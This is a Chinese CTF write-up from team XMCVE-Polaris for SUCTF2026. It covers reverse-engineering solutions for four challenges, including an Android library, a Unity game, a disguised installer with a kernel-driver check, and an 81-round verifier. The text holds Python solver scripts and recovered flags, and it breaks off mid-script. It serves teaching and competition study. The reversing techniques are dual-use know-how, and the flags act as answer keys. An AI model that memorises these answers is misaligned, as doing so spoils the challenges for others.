<!-- 来源：https://blog.xmcve.com/2026/03/17/SUCTF2026-Writeup/ ｜ 抓取：2026-10-12 13:11 ｜ 发布：2026-03-17 -->
# SUCTF2026 Writeup

> 赛事：2026SUCTF ｜ 方向：collections ｜ 原文：https://blog.xmcve.com/2026/03/17/SUCTF2026-Writeup/
> 发布日期：2026-03-17 ｜ 抓取日期：2026-10-12
> 用途：本机离线查阅（`kb search --kind cnwp`）。**版权归原作者**，不外发、不再分发。

本次 SUCTF 2026，我们XMCVE-Polaris战队排名第6。

| 排名 |

| 队伍 |

| 总分 |

| 1 |

| F1ux |

| 16940 |

| 2 |

| dda_com |

| 13594 |

| 3 |

| infobahn |

| 12711 |

| 4 |

| 0psu3 |

| 12499 |

| 5 |

| Arr3stY0u |

| 12293 |

| 6 |

| XMCVE-Polaris |

| 11932 |

| 7 |

| L |

| 11910 |

| 8 |

| lzé·æ³½ |

| 11757 |

| 9 |

| Rainbow7 |

| 10847 |

| 10 |

| W4terDr0p |

| 10789 |

## RE

### SU_flumel

解题过程

1. 样本识别

目标样本为 new_apk/unpacked/lib/x86_64/libjunk.so 。

核心校验函数为导出符号 qk9v ，地址 0x4490 。

函数入口处存在基础参数约束：

n36 == 36

n256 >= 256

a1 != NULL

a3 != NULL

运行时日志中可见有效调用样本：

work_tmp/qk9v_state_watch.log 行 359 ： n36=36 n256=2501101

行 360 ： a1=3d2716d603fbccf4...f7a9e17f

2. 入口定位

qk9v 末尾比较段位于 0x5f60 附近

关键指令证据在 analysis/new_qk9v_5f60_6068.txt ：

0x5f73 : cmp $0x30,%rax ，要求缓冲区长度为 0x30 （48 字节）

0x5f8e : 与 0x1ff0 常量块异或

0x5fae : 与 0x1fd0 常量块异或

0x5fbb : 与 0x2010 常量块异或

0x5fc3 : 读取偏移 0x2f 字节并与 0xcf 比较

0x604e : sete 产出最终真假

该段逻辑等价于“48 字节密文逐段比对”。

3. 逻辑还原

比较目标由四段 rodata + 固定字节组成，可还原为 48 字节 targetCT ：

CT[0:16] = *(0x1ff0)

CT[16:32] = *(0x2000)

CT[32] = 0x60

CT[33] = 0xF9

CT[34:38] = *(0x1fd0)[0:4]

CT[38] = 0x00

CT[39:47] = *(0x2010)[0:8]

CT[47] = 0xCF

得到：

```text
569670de6d7e270e7e27a189cec7082ba1883f69796631adbd7c6d0fea9f281d60f9d1277f1b007c36d631727753edcf
```

qk9v 前段会基于 cache.snap.bundle 计算哈希，再与两段 16 字节常量混合生成 key/iv。

关键常量：

0x1fe0 : youknowwhatImean

0x2020 : itsallintheflow!

4. 数据提取

key/iv 生成公式可按循环还原：

key[i] = s1[i] XOR ((fnv32 + i) & 0xff) XOR bundle[(11 + 17*i) % n]

iv[i] = s2[i] XOR ((crc_byte + 3*i) & 0xff) XOR bundle[(7 + 29*i) % n]

其中：

fnv32 为 bundle 的 FNV-1a 32 位结果

crc_byte = ((~crc_state) >> 8) & 0xff

解密 targetCT ：

```text
AES-CBC-DEC(targetCT, key, iv) -> targetA1 || PKCS7
```

得到：

targetA1 = 2f3314c304c1fa86dbd85e331093d5959d7eae4bc2a903315194e53c9ca07babd8d8d743

运行时已知映射（输入 A*36 ）：

input_A = 41 * 36

a1_A = 3d2716d603fbccf4aba8401661bca78ba50f9a55e88672074fbd970fb0d20fb5f7a9e17f

输入侧流可写为：

```text
stream = input_A XOR a1_A
flag = targetA1 XOR stream
```

6. 解题脚本

```python
#!/usr/bin/env python3

"""
Solve SU_flumel (attachment2).

Repro chain:
1) Derive key/iv from cache.snap.bundle + new libjunk.so constants.
2) Rebuild 48-byte target ciphertext from qk9v compare constants.
3) AES-CBC decrypt target ciphertext to get required 36-byte a1.
4) Use known probe mapping (input='A'*36 -> observed a1) to recover flag.
"""

from
 pathlib 
import
 Path

from
 Crypto
.
Cipher 
import
 AES

def
 
fnv1a32
(
data
:
 
bytes
)
 
-
>
 
int
:

 h 
=
 
0x811C9DC5

 
for
 b 
in
 data
:

 h 
=
 
(
(
h 
^
 b
)
 
*
 
0x01000193
)
 
&
 
0xFFFFFFFF

 
return
 h

def
 
crc32_byte_for_iv
(
data
:
 
bytes
)
 
-
>
 
int
:

 table 
=
 
[
]

 
for
 i 
in
 
range
(
256
)
:

 c 
=
 i
 
for
 _ 
in
 
range
(
8
)
:

 c 
=
 
(
0xEDB88320
 
^
 
(
c 
>>
 
1
)
)
 
if
 
(
c 
&
 
1
)
 
else
 
(
c 
>>
 
1
)

 table
.
append
(
c 
&
 
0xFFFFFFFF
)

 state 
=
 
0xFFFFFFFF

 i 
=
 
0

 lim 
=
 
len
(
data
)
 
&
 
~
1

 
while
 i 
<
 lim
:

 t 
=
 table
[
(
state 
^
 data
[
i
]
)
 
&
 
0xFF
]
 
^
 
(
state 
>>
 
8
)

 state 
=
 table
[
(
t 
^
 data
[
i 
+
 
1
]
)
 
&
 
0xFF
]
 
^
 
(
t 
>>
 
8
)

 i 
+=
 
2

 
if
 
len
(
data
)
 
&
 
1
:

 state 
=
 table
[
(
state 
^
 data
[
-
1
]
)
 
&
 
0xFF
]
 
^
 
(
state 
>>
 
8
)

 
return
 
(
(
~
state
)
 
>>
 
8
)
 
&
 
0xFF

def
 
derive_key_iv
(
bundle
:
 
bytes
,
 lib
:
 
bytes
)
 
-
>
 
tuple
[
bytes
,
 
bytes
]
:

 n 
=
 
len
(
bundle
)

 h 
=
 fnv1a32
(
bundle
)

 crc_byte 
=
 crc32_byte_for_iv
(
bundle
)

 s1 
=
 lib
[
0x1FE0
:
0x1FF0
]
 
# "youknowwhatImean"

 s2 
=
 lib
[
0x2020
:
0x2030
]
 
# "itsallintheflow!"

 key 
=
 
bytearray
(
16
)

 iv 
=
 
bytearray
(
16
)

 
for
 i 
in
 
range
(
16
)
:

 idx1 
=
 
(
11
 
+
 
17
 
*
 i
)
 
%
 n
 idx2 
=
 
(
7
 
+
 
29
 
*
 i
)
 
%
 n
 key
[
i
]
 
=
 s1
[
i
]
 
^
 
(
(
h 
+
 i
)
 
&
 
0xFF
)
 
^
 bundle
[
idx1
]

 iv
[
i
]
 
=
 s2
[
i
]
 
^
 
(
(
crc_byte 
+
 
3
 
*
 i
)
 
&
 
0xFF
)
 
^
 bundle
[
idx2
]

 
return
 
bytes
(
key
)
,
 
bytes
(
iv
)

def
 
build_target_ct
(
lib
:
 
bytes
)
 
-
>
 
bytes
:

 ct 
=
 
bytearray
(
48
)

 ct
[
0
:
16
]
 
=
 lib
[
0x1FF0
:
0x2000
]

 ct
[
16
:
32
]
 
=
 lib
[
0x2000
:
0x2010
]

 ct
[
32
]
 
=
 
0x60

 ct
[
33
]
 
=
 
0xF9

 ct
[
34
:
38
]
 
=
 lib
[
0x1FD0
:
0x1FD4
]

 ct
[
38
]
 
=
 
0x00

 ct
[
39
:
47
]
 
=
 lib
[
0x2010
:
0x2018
]

 ct
[
47
]
 
=
 
0xCF

 
return
 
bytes
(
ct
)

def
 
pkcs7_unpad
(
data
:
 
bytes
)
 
-
>
 
bytes
:

 pad 
=
 data
[
-
1
]

 
if
 pad 
<
 
1
 
or
 pad 
>
 
16
 
or
 data
[
-
pad
:
]
 
!=
 
bytes
(
[
pad
]
)
 
*
 pad
:

 
raise
 ValueError
(
"invalid PKCS7 padding"
)

 
return
 data
[
:
-
pad
]

def
 
recover_flag_bytes
(
target_a1
:
 
bytes
)
 
-
>
 
bytes
:

 
# From historical runtime logs:

 
# input = "A"*36

 
# observed a1 = 3d2716d603fbccf4aba8401661bca78ba50f9a55e88672074fbd970fb0d20fb5f7a9e17f

 known_input 
=
 
b"A"
 
*
 
36

 known_a1 
=
 
bytes
.
fromhex
(

 
"3d2716d603fbccf4aba8401661bca78ba50f9a55e88672074fbd970fb0d20fb5f7a9e17f"

 
)

 stream 
=
 
bytes
(
a 
^
 b 
for
 a
,
 b 
in
 
zip
(
known_input
,
 known_a1
)
)

 
return
 
bytes
(
a 
^
 b 
for
 a
,
 b 
in
 
zip
(
target_a1
,
 stream
)
)

def
 
main
(
)
 
-
>
 
None
:

 root 
=
 Path
(
__file__
)
.
resolve
(
)
.
parents
[
1
]

 bundle_path 
=
 root 
/
 
"new_apk/unpacked/assets/flutter_assets/bundles/cache.snap.bundle"

 lib_path 
=
 root 
/
 
"new_apk/unpacked/lib/x86_64/libjunk.so"

 bundle 
=
 bundle_path
.
read_bytes
(
)

 lib 
=
 lib_path
.
read_bytes
(
)

 key
,
 iv 
=
 derive_key_iv
(
bundle
,
 lib
)

 target_ct 
=
 build_target_ct
(
lib
)

 pt 
=
 AES
.
new
(
key
,
 AES
.
MODE_CBC
,
 iv
=
iv
)
.
decrypt
(
target_ct
)

 target_a1 
=
 pkcs7_unpad
(
pt
)

 flag 
=
 recover_flag_bytes
(
target_a1
)

 
print
(
f"key = 
{
key
.
hex
(
)
}
"
)

 
print
(
f"iv = 
{
iv
.
hex
(
)
}
"
)

 
print
(
f"targetCT = 
{
target_ct
.
hex
(
)
}
"
)

 
print
(
f"targetA1 = 
{
target_a1
.
hex
(
)
}
"
)

 
print
(
f"flag = 
{
flag
.
decode
(
'ascii'
)
}
"
)

if
 __name__ 
==
 
"__main__"
:

 main
(
)
```

Flag

```text
SUCTF{w311_d0n3_y0u_kn0w_h3rm35_n0w}
```

### SU_easygal

解题过程

1. 样本定位与类型判断

题目目录在 D:\CTF\题目\赛题\SUCTF2\SU_easygal\app ，入口可执行文件是 Unity IL2CPP 程序：

esaygal.exe

GameAssembly.dll

esaygal_Data\global-metadata.dat

先确认整体文件结构：

```powershell
Get-ChildItem
 
-
Force D:\CTF\题目\赛题\SUCTF2\SU_easygal

Get-ChildItem
 
-
Force D:\CTF\题目\赛题\SUCTF2\SU_easygal\app
```

2. 抽剧情配置

这题关键配置（权重上限、真结局目标值、节点数据）在 resources.assets 里，里面嵌了 JSON。

通过 brace matching 可以稳定抽出对象，拿到：

maxWeight = 132

trueEndingValue = 322

verificationMethod = "DP count exact optimum paths"

nodeCount = 60

可直接运行：

```powershell
@
'
import json, pathlib
p = pathlib.Path(r"SU_easygal\app\esaygal_Data\resources.assets")
raw = p.read_bytes()
pos = raw.find(b'
"meta"
')
start = raw.rfind(b"{", 0, pos)
depth = 0
in_str = False
esc = False
end = -1
i = start
while i < len(raw):
 c = raw[i]
 if in_str:
 if esc:
 esc = False
 elif c == 92:
 esc = True
 elif c == 34:
 in_str = False
 else:
 if c == 34:
 in_str = True
 elif c == 123:
 depth += 1
 elif c == 125:
 depth -= 1
 if depth == 0:
 end = i + 1
 break
 i += 1
obj = json.loads(raw[start:end].decode("utf-8"))
print(obj["meta"])
print("node_count =", len(obj["nodes"]))
print("node_1 =", obj["nodes"][0]["choices"])
'
@ 
|
 python 
-
```

3. 定位关键函数与结束判定逻辑

先在 dump.cs 里定位关键符号：

```powershell
rg 
-
n 
"BuildTrueEndingFlag|EvaluateEnding|SetProgress|maxWeight|trueEndingValue|verificationMethod"
 D:\CTF\题目\赛题\SUCTF2\SU_easygal\analysis\il2cppdumper\dump
.
cs
```

会看到：

FlagUtility.BuildTrueEndingFlag(...)

GameManager.EvaluateEnding(...)

GameStateStore.SetProgress(...)

再从 script.json 对地址：

```powershell
@
'
import json, pathlib
p = pathlib.Path(r"SU_easygal\analysis\il2cppdumper\script.json")
obj = json.loads(p.read_text(encoding="utf-8"))
for target in ["FlagUtility$$BuildTrueEndingFlag", "GameManager$$EvaluateEnding", "GameStateStore$$SetProgress"]:
 hits = [x for x in obj["ScriptMethod"] if x["Name"] == target]
 for h in hits:
 a = int(h["Address"])
 print(target, "=>", hex(a), h["Signature"])
'
@ 
|
 python 
-
```

其中 GameManager$$EvaluateEnding 地址是 0x66b4b0 ，与 analysis\gm_eval_pdr.txt 对应。

对照 gm_eval_pdr.txt 的关键分支：

```powershell
rg 
-
n 
-
F 
-
e 
"cmp dword [rcx + 0x44]"
 
-
e 
"cmp dword [rcx + 0x48]"
 
-
e 
"mov edx, 3"
 
-
e 
"inc edx"
 SU_easygal\analysis\gm_eval_pdr
.
txt
```

核心含义可还原为：

currentWeight > maxWeight -> Failure

否则比较 currentValue 与 trueEndingValue

相等 -> True ，不等 -> Normal

4. 用 DP 求 60 节点唯一真结局路线

每个节点必须二选一（A/B），每个选项都有 (weight, value) 。

目标是满足真结局判定： weight <= 132 且 value == 322 。

按题内提示 verificationMethod = DP count exact optimum paths ，对 60 节点做动态规划并统计最优路径条数。

最终得到唯一路线：

```text
BBABAABAAAAAAABBABAAAABBBBABBBBBBBBAAABAAABABAAABBBABBBBAAAB
```

对应累积值：

weight = 132

value = 322

5. 还原 BuildTrueEndingFlag

stringliteral.json 里有格式串： SUCTF{{{0}}} 。

结合函数行为可还原为：

收集 60 次选择得到 markers

直接拼接为一个字符串（无分隔符）

计算 md5(marker_concat)

套格式 SUCTF{md5}

即：

```text
flag = "SUCTF{" + md5("".join(markers)).hexdigest() + "}"
```

计算结果：

```text
SUCTF{92d1c2c3f6e55fabbc3a6ffde57c7341}
```

解题脚本

```python
#!/usr/bin/env python3

from
 __future__ 
import
 annotations

import
 argparse

import
 hashlib

import
 json

from
 dataclasses 
import
 dataclass

from
 pathlib 
import
 Path

from
 typing 
import
 Dict
,
 List
,
 Tuple

@dataclass
(
frozen
=
True
)

class
 
Choice
:

 pick
:
 
str

 weight
:
 
int

 value
:
 
int

 flag
:
 
str

 marker
:
 
str

@dataclass
(
frozen
=
True
)

class
 
Node
:

 node_id
:
 
str

 choice_a
:
 Choice
 choice_b
:
 Choice

def
 
extract_story_json
(
resources_path
:
 Path
)
 
-
>
 Dict
:

 raw 
=
 resources_path
.
read_bytes
(
)

 marker 
=
 
b'"meta"'

 pos 
=
 raw
.
find
(
marker
)

 
if
 pos 
<
 
0
:

 
raise
 RuntimeError
(
'Cannot find JSON marker "meta" in resources.assets'
)

 start 
=
 raw
.
rfind
(
b"{"
,
 
0
,
 pos
)

 
if
 start 
<
 
0
:

 
raise
 RuntimeError
(
"Cannot locate JSON start brace"
)

 depth 
=
 
0

 in_string 
=
 
False

 escaping 
=
 
False

 end 
=
 
-
1

 i 
=
 start
 
while
 i 
<
 
len
(
raw
)
:

 ch 
=
 raw
[
i
]

 
if
 in_string
:

 
if
 escaping
:

 escaping 
=
 
False

 
elif
 ch 
==
 
0x5C
:

 escaping 
=
 
True

 
elif
 ch 
==
 
0x22
:

 in_string 
=
 
False

 
else
:

 
if
 ch 
==
 
0x22
:

 in_string 
=
 
True

 
elif
 ch 
==
 
0x7B
:

 depth 
+=
 
1

 
elif
 ch 
==
 
0x7D
:

 depth 
-=
 
1

 
if
 depth 
==
 
0
:

 end 
=
 i 
+
 
1

 
break

 i 
+=
 
1

 
if
 end 
<
 
0
:

 
raise
 RuntimeError
(
"Cannot locate JSON end brace"
)

 
return
 json
.
loads
(
raw
[
start
:
end
]
.
decode
(
"utf-8"
)
)

def
 
load_nodes
(
story
:
 Dict
)
 
-
>
 List
[
Node
]
:

 nodes
:
 List
[
Node
]
 
=
 
[
]

 
for
 item 
in
 story
[
"nodes"
]
:

 c0
,
 c1 
=
 item
[
"choices"
]

 nodes
.
append
(

 Node
(

 node_id
=
item
[
"id"
]
,

 choice_a
=
Choice
(

 pick
=
"A"
,

 weight
=
int
(
c0
[
"weight"
]
)
,

 value
=
int
(
c0
[
"value"
]
)
,

 flag
=
str
(
c0
[
"flag"
]
)
,

 marker
=
str
(
c0
[
"marker"
]
)
,

 
)
,

 choice_b
=
Choice
(

 pick
=
"B"
,

 weight
=
int
(
c1
[
"weight"
]
)
,

 value
=
int
(
c1
[
"value"
]
)
,

 flag
=
str
(
c1
[
"flag"
]
)
,

 marker
=
str
(
c1
[
"marker"
]
)
,

 
)
,

 
)

 
)

 
return
 nodes

def
 
solve_optimal_paths
(
nodes
:
 List
[
Node
]
,
 max_weight
:
 
int
)
 
-
>
 List
[
Tuple
[
int
,
 
int
,
 
str
]
]
:

 neg_inf 
=
 
-
10
**
18

 dp
:
 List
[
Tuple
[
int
,
 
int
,
 
str
]
]
 
=
 
[
(
neg_inf
,
 
0
,
 
""
)
 
for
 _ 
in
 
range
(
max_weight 
+
 
1
)
]

 dp
[
0
]
 
=
 
(
0
,
 
1
,
 
""
)

 
for
 node 
in
 nodes
:

 next_dp
:
 List
[
Tuple
[
int
,
 
int
,
 
str
]
]
 
=
 
[
(
neg_inf
,
 
0
,
 
""
)
 
for
 _ 
in
 
range
(
max_weight 
+
 
1
)
]

 
for
 w
,
 
(
best_val
,
 count
,
 path
)
 
in
 
enumerate
(
dp
)
:

 
if
 count 
==
 
0
:

 
continue

 
for
 choice 
in
 
(
node
.
choice_a
,
 node
.
choice_b
)
:

 nw 
=
 w 
+
 choice
.
weight
 
if
 nw 
>
 max_weight
:

 
continue

 nv 
=
 best_val 
+
 choice
.
value
 old_val
,
 old_count
,
 old_path 
=
 next_dp
[
nw
]

 
if
 nv 
>
 old_val
:

 next_dp
[
nw
]
 
=
 
(
nv
,
 count
,
 path 
+
 choice
.
pick
)

 
elif
 nv 
==
 old_val
:

 next_dp
[
nw
]
 
=
 
(
old_val
,
 old_count 
+
 count
,
 old_path
)

 dp 
=
 next_dp
 
return
 dp

def
 
apply_route
(
nodes
:
 List
[
Node
]
,
 route
:
 
str
)
:

 rows 
=
 
[
]

 total_weight 
=
 
0

 total_value 
=
 
0

 flags
:
 List
[
str
]
 
=
 
[
]

 markers
:
 List
[
str
]
 
=
 
[
]

 
for
 idx
,
 
(
node
,
 pick
)
 
in
 
enumerate
(
zip
(
nodes
,
 route
)
,
 start
=
1
)
:

 choice 
=
 node
.
choice_a 
if
 pick 
==
 
"A"
 
else
 node
.
choice_b
 total_weight 
+=
 choice
.
weight
 total_value 
+=
 choice
.
value
 flags
.
append
(
choice
.
flag
)

 markers
.
append
(
choice
.
marker
)

 rows
.
append
(

 
(

 idx
,

 node
.
node_id
,

 pick
,

 choice
.
weight
,

 choice
.
value
,

 total_weight
,

 total_value
,

 choice
.
flag
,

 choice
.
marker
,

 
)

 
)

 
return
 rows
,
 total_weight
,
 total_value
,
 flags
,
 markers

def
 
main
(
)
 
-
>
 
None
:

 default_root 
=
 Path
(
__file__
)
.
resolve
(
)
.
parents
[
1
]

 parser 
=
 argparse
.
ArgumentParser
(
description
=
"Solve SU_easygal and rebuild final flag"
)

 parser
.
add_argument
(

 
"--resources"
,

 
type
=
Path
,

 default
=
default_root 
/
 
"app"
 
/
 
"esaygal_Data"
 
/
 
"resources.assets"
,

 
help
=
"Path to resources.assets"
,

 
)

 parser
.
add_argument
(

 
"--hide-steps"
,

 action
=
"store_true"
,

 
help
=
"Hide full per-node step table"
,

 
)

 args 
=
 parser
.
parse_args
(
)

 story 
=
 extract_story_json
(
args
.
resources
)

 meta 
=
 story
[
"meta"
]

 nodes 
=
 load_nodes
(
story
)

 max_weight 
=
 
int
(
meta
[
"maxWeight"
]
)

 true_ending_value 
=
 
int
(
meta
[
"trueEndingValue"
]
)

 verification_method 
=
 
str
(
meta
.
get
(
"verificationMethod"
,
 
""
)
)

 dp 
=
 solve_optimal_paths
(
nodes
,
 max_weight
)

 best_value 
=
 
max
(
v 
for
 v
,
 c
,
 _ 
in
 dp 
if
 c 
>
 
0
)

 true_states 
=
 
[
(
w
,
 c
,
 p
)
 
for
 w
,
 
(
v
,
 c
,
 p
)
 
in
 
enumerate
(
dp
)
 
if
 c 
>
 
0
 
and
 v 
==
 true_ending_value
]

 
if
 
not
 true_states
:

 
raise
 RuntimeError
(
"No path reaches trueEndingValue under maxWeight"
)

 true_path_count 
=
 
sum
(
c 
for
 _
,
 c
,
 _ 
in
 true_states
)

 chosen_weight
,
 chosen_count
,
 chosen_route 
=
 true_states
[
0
]

 
if
 true_path_count 
>
 
1
:

 chosen_weight
,
 chosen_count
,
 chosen_route 
=
 
sorted
(
true_states
,
 key
=
lambda
 x
:
 x
[
0
]
)
[
0
]

 rows
,
 final_weight
,
 final_value
,
 flags
,
 markers 
=
 apply_route
(
nodes
,
 chosen_route
)

 marker_concat 
=
 
""
.
join
(
markers
)

 digest 
=
 hashlib
.
md5
(
marker_concat
.
encode
(
"utf-8"
)
)
.
hexdigest
(
)

 flag 
=
 
f"SUCTF{{
{
digest
}
}}"

 
print
(
"=== SU_easygal Solver ==="
)

 
print
(
f"resources: 
{
args
.
resources
}
"
)

 
print
(
f"nodeCount: 
{
len
(
nodes
)
}
"
)

 
print
(
f"maxWeight: 
{
max_weight
}
"
)

 
print
(
f"trueEndingValue: 
{
true_ending_value
}
"
)

 
print
(
f"verificationMethod: 
{
verification_method
}
"
)

 
print
(
f"bestValueUnderWeight: 
{
best_value
}
"
)

 
print
(
f"states@trueEndingValue: 
{
[
(
w
,
 c
)
 
for
 w
,
 c
,
 _ 
in
 true_states
]
}
"
)

 
print
(
f"truePathCount: 
{
true_path_count
}
"
)

 
print
(
f"chosenRouteWeight: 
{
chosen_weight
}
"
)

 
print
(
f"chosenRoute: 
{
chosen_route
}
"
)

 
print
(
f"finalWeight/finalValue: 
{
final_weight
}
/
{
final_value
}
"
)

 
print
(
f"markerConcatLength: 
{
len
(
marker_concat
)
}
"
)

 
print
(
f"md5(markerConcat): 
{
digest
}
"
)

 
print
(
f"flag: 
{
flag
}
"
)

 
if
 
not
 args
.
hide_steps
:

 
print
(
"\nidx node pick weight value cum_weight cum_value flag marker"
)

 
for
 row 
in
 rows
:

 
print
(

 
f"
{
row
[
0
]
:
02d
}
 
{
row
[
1
]
:
>3
}
 
{
row
[
2
]
}
 "

 
f"
{
row
[
3
]
:
>2
}
 
{
row
[
4
]
:
>2
}
 
{
row
[
5
]
:
>3
}
 
{
row
[
6
]
:
>3
}
 "

 
f"
{
row
[
7
]
}
 
{
row
[
8
]
}
"

 
)

 
print
(
"\nroute_for_submit ="
,
 chosen_route
)

 
print
(
"markers_concat ="
,
 marker_concat
)

 
print
(
"flags_joined ="
,
 
","
.
join
(
flags
)
)

if
 __name__ 
==
 
"__main__"
:

 main
(
)
```

### SU_Lock

解题过程

1. 安装包初步定位

拿到文件 Everything_Setup_1.4.1.exe 先做壳层识别，确认是 Inno Setup。

把脚本拆出来后，能看到 Locksetup.exe 在 [Files] 和 [Run] 都带了 ShouldDseployMalware 条件，这一步基本可以判断：主程序是伪装，真正校验在二阶段。

2. 提取安装包密码并完整解包

继续看 CompiledCode.bin ，能抓到几组关键符号：

ISTESTMODEENABLED

ISAVRUNNING

SHOULDDEPLOYMALWARE

suctf

其中 suctf 就是 Inno 解包密码，使用下面命令可以拿到完整文件：

```bash
innounp 
-x
 
-m
 
-psuctf
 Everything_Setup_1.4.1.exe
```

解包后关键二阶段样本就是 Locksetup.exe 。

3. Locksetup.exe 二阶段解密

Locksetup.exe 是 Rust 程序，字符串里能看到 SUCTF2026 ，顺着引用可还原出 RC4 风格解密流程。

它会解出两个 PE：

screenlock.exe （用户态）

encryption.sys （驱动态）

到这里校验链条已经明确：用户态变换 + 驱动态最终比对。

4. screenlock.exe 用户态校验逻辑

用户输入先经过 GetWindowTextW 读取并转 UTF-8，然后做一个硬长度判断：必须是 0x28 （40 字节）。

通过后会把 40 字节拆成 10 个 dword，执行 11 轮 TEA/XXTEA 风格变换，最后调用 DeviceIoControl 把结果送到驱动校验。

也就是说，想拿到明文输入，核心是把驱动中的目标值逆回去。

5. encryption.sys 驱动与 VM 逻辑

驱动 DeviceControlDispatch 里有两个关键 IOCTL：

0x222004 ：返回变换参数

0x222008 ：校验 10 个 dword 是否匹配

内部不是直接写死比较，而是走一个小 VM 解释器 ExecuteVmScript ，指令语义如下：

0x10 ：寄存器写立即数

0x20 ：寄存器写回输出缓冲

0x30 ：从输入缓冲读 dword

0x40 ：比较寄存器

0xFF ：成功返回

脚本 1 运行后可得：

delta = 0x9E376A8E

key = [0xDEADBEEF, 0xCAFEBABE, 0x1337C0DE, 0x0BADF00D]

脚本 2 可提取 10 个目标常量：

8DA1E7B1 CAA432E5 6EEC27BC EFC12B53 FA7505C2 54AC88A6 2F96AD99 77741A15 3E8673C1 C2B9F282

6. 逆运算还原输入

把用户态 11 轮变换按相反顺序做逆运算，输入用上面 10 个目标常量，最终恢复到 40 字节明文`

解题脚本

```python
import
 struct

def
 
u32
(
x
)
:

 
return
 x 
&
 
0xFFFFFFFF

def
 
mx
(
y
,
 z
,
 sumv
,
 k
)
:

 
return
 u32
(

 
(
(
(
z 
<<
 
3
)
 
&
 
0xFFFFFFFF
)
 
^
 
(
y 
>>
 
4
)
)

 
+
 
(
(
z 
>>
 
2
)
 
^
 
(
(
y 
<<
 
5
)
 
&
 
0xFFFFFFFF
)
)

 
^
 
(
(
y 
^
 k
)
 
+
 
(
z 
^
 sumv
)
)

 
)

def
 
xxtea_like_decrypt
(
words
,
 delta
,
 key_words
,
 rounds
=
11
)
:

 v 
=
 words
[
:
]

 n 
=
 
len
(
v
)

 sumv 
=
 u32
(
delta 
*
 rounds
)

 
for
 _ 
in
 
range
(
rounds
)
:

 e 
=
 
(
sumv 
>>
 
2
)
 
&
 
3

 y 
=
 v
[
n 
-
 
2
]

 z 
=
 v
[
0
]

 v
[
n 
-
 
1
]
 
=
 u32
(
v
[
n 
-
 
1
]
 
-
 mx
(
y
,
 z
,
 sumv
,
 key_words
[
(
(
n 
-
 
1
)
 
&
 
3
)
 
^
 e
]
)
)

 
for
 p 
in
 
range
(
n 
-
 
2
,
 
-
1
,
 
-
1
)
:

 y 
=
 v
[
p 
-
 
1
]
 
if
 p 
>
 
0
 
else
 v
[
n 
-
 
1
]

 z 
=
 v
[
p 
+
 
1
]

 v
[
p
]
 
=
 u32
(
v
[
p
]
 
-
 mx
(
y
,
 z
,
 sumv
,
 key_words
[
(
p 
&
 
3
)
 
^
 e
]
)
)

 sumv 
=
 u32
(
sumv 
-
 delta
)

 
return
 v

def
 
main
(
)
:

 delta 
=
 
0x9E376A8E

 key_words 
=
 
[
0xDEADBEEF
,
 
0xCAFEBABE
,
 
0x1337C0DE
,
 
0x0BADF00D
]

 cipher_words 
=
 
[

 
0x8DA1E7B1
,
 
0xCAA432E5
,
 
0x6EEC27BC
,
 
0xEFC12B53
,
 
0xFA7505C2
,

 
0x54AC88A6
,
 
0x2F96AD99
,
 
0x77741A15
,
 
0x3E8673C1
,
 
0xC2B9F282
,

 
]

 plain_words 
=
 xxtea_like_decrypt
(
cipher_words
,
 delta
,
 key_words
,
 rounds
=
11
)

 raw 
=
 
b""
.
join
(
struct
.
pack
(
"<I"
,
 w
)
 
for
 w 
in
 plain_words
)

 flag 
=
 raw
.
decode
(
"utf-8"
)

 
print
(
f"delta = 0x
{
delta
:
08X
}
"
)

 
print
(
"key_words ="
,
 
[
f"0x
{
x
:
08X
}
"
 
for
 x 
in
 key_words
]
)

 
print
(
"cipher_words="
,
 
[
f"0x
{
x
:
08X
}
"
 
for
 x 
in
 cipher_words
]
)

 
print
(
"Recovered flag:"
,
 flag
)

if
 __name__ 
==
 
"__main__"
:

 main
(
)
```

Flag

```none
SUCTF{SJCMA23-AX8MQ3IU-8UHCSO90-QCM1S0L}
```

### SU_West

解题过程

1. 文件与题型确认

题目核心文件是：

SU_West\SU_West\Journey_to_the_West.exe

样本是 x64 PE。程序没有外部网络依赖，核心是本地 81 轮校验。

基线测试（81 个 1000000000000000 ）：

```text
all inputs collected, starting verification...
incorrect at round 1 (layer 1)
```

这说明：

输入格式是“81 个字段”；

每轮有独立 layer；

失败时会回报 round 和 layer。

2. 主流程定位

main ： 0x140001000

收集输入： sub_1400012C0 （ 0x1400012C0 ）

总校验： sub_1400013B0 （ 0x1400013B0 ）

main 的核心逻辑很直白：

调反调试检查；

调 sub_1400012C0 收 81 个输入；

调 sub_1400013B0 校验；

成功打印 correct ，失败打印 incorrect at round %zu (layer %u) 。

这几个字符串可直接做 xref 定位：

"all inputs collected, starting verification..."

"incorrect at round %zu (layer %u)\n"

"correct"

3. 输入格式限制

格式检查函数： sub_140013070 （ 0x140013070 ）。

可见约束：

只能是数字字符；

长度必须是 16；

数值范围： 最小 1000000000000000 （ 10^15 ） 最大 9999999999999999 （ 10^16 - 1 ）

最小 1000000000000000 （ 10^15 ）

最大 9999999999999999 （ 10^16 - 1 ）

范围判断代码证据：

(v7 - 1000000000000000) < 0x1FF973CAFA8000

4. 81 轮调度机制

总校验函数 sub_1400013B0 里有两张关键表：

轮次到 layer 的映射： byte_14003DEE0

layer 到函数指针的映射： funcs_140001499 （实际表地址 0x14002A480 ）

调度方式是：

第 i 轮取 layer = byte_14003DEE0[i]

调 funcs[layer](state, input[i])

所以不是“round i 调第 i 个函数”，而是“round i 先查 layer，再按 layer 查函数”。

样例（脚本提取）：

```text
round1: layer=1, func=0x140001eb0, q19=0x53d2b3440e4c2bec
round2: layer=76, func=0x140011130, q19=0xf0c771493081d830
round3: layer=32, func=0x140008220, q19=0x607fa19fb360e244
round81: layer=21, func=0x140005e70, q19=0x8910c6e04df7341d
```

5. 单层函数结构与可逆点

任意一层函数结构基本一致。

用 layer 1 的 sub_140001EB0 和 layer 81 的 sub_1400120E0 做对照最清楚。

共性：

先做若干状态混淆（ sub_140012480 / sub_140012630 / sub_140012780 ）；

再算一个 64 位值（ sub_140012940 ）；

与层内常量比较（本层表里 q[19] ）；

通过后再更新状态并进入下一轮。

证据点：

sub_140001EB0 ： sub_140012940(...) == 0x53D2B3440E4C2BEC

sub_1400120E0 ： sub_140012940(...) == 0xD8E9676274C9F4CD

这说明目标值不是运行时随机数，而是层表常量，可静态提取。

6. 解法：逐轮逆推输入

每层目标常量取 q[19] ；

逆 sub_140012940 、逆 sub_140012630 、逆 sub_140012480 ，得到本轮输入；

下一轮逆推需要新的状态 s0 ，用 Frida 在每轮函数入口读 state[0] ；

81 轮循环，得到完整 argv 串。

```python
#!/usr/bin/env python3

import
 argparse

import
 struct

import
 subprocess

import
